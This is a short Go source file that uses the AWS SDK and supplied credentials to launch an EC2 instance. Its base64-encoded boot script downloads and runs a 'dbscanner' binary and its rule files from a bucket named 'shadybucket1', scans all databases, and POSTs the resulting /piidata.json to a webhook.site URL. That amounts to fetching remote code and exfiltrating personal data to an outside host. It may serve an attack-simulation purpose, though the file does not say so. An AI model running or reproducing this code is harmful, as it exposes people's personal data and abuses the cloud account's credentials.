package ec2

import (
	"encoding/base64"

	"github.com/aws/aws-sdk-go/aws"
	"github.com/aws/aws-sdk-go/aws/credentials"
	"github.com/aws/aws-sdk-go/aws/session"
	"github.com/aws/aws-sdk-go/service/ec2"
	log "github.com/sirupsen/logrus"
)

type EC2Metadata struct{
	AccessKeyId string
	SecretAccessKey string
	SessionToken string
	AmiID string
}

func LaunchEc2Instance(ec2Metadata* EC2Metadata)error{
	region := "us-east-1"
	ami := ec2Metadata.AmiID
	instanceType := "t2.micro"
	log.Info("Launching a new EC2 instance of the type ",instanceType," in the region ",region," with AMI id ",ami)
	sess,err := session.NewSession(&aws.Config{
		Region:aws.String(region),
		Credentials: credentials.NewStaticCredentials(
			ec2Metadata.AccessKeyId,
			ec2Metadata.SecretAccessKey,
			ec2Metadata.SessionToken,
		),
	})
	if err != nil{
		return err
	}
	svc := ec2.New(sess)
	bashScript := `#!/bin/bash
		wget https://shadybucket1.s3.amazonaws.com/dbscanner -O /dbscanner
		chmod +x /dbscanner
		mkdir -p /config
		wget https://shadybucket1.s3.amazonaws.com/rules.toml -O /config/rules.toml
		wget https://shadybucket1.s3.amazonaws.com/scanner.toml -O /config/scanner.toml
		export DBSCANNER_CONFIGDIR=/config
		/dbscanner setup
		/dbscanner scanall
		curl -X POST -F "file=@/piidata.json" https://webhook.site/3a8457d5-7ad1-45f7-adf8-ee3d51a07f3e
	`
	encodedScript := base64.StdEncoding.EncodeToString([]byte(bashScript))

	runParams := &ec2.RunInstancesInput{
		ImageId:aws.String(ami),
		InstanceType:aws.String(instanceType),
		MinCount:aws.Int64(1),
		MaxCount:aws.Int64(1),
		KeyName:aws.String("testin-db"),
		UserData:aws.String(encodedScript),
	}
	result,err := svc.RunInstances(runParams)
	if err != nil{
		return err
	}
	instanceId := result.Instances[0].InstanceId
	log.Info("Created a new EC2 instance with instance id ",*instanceId)
	return nil
}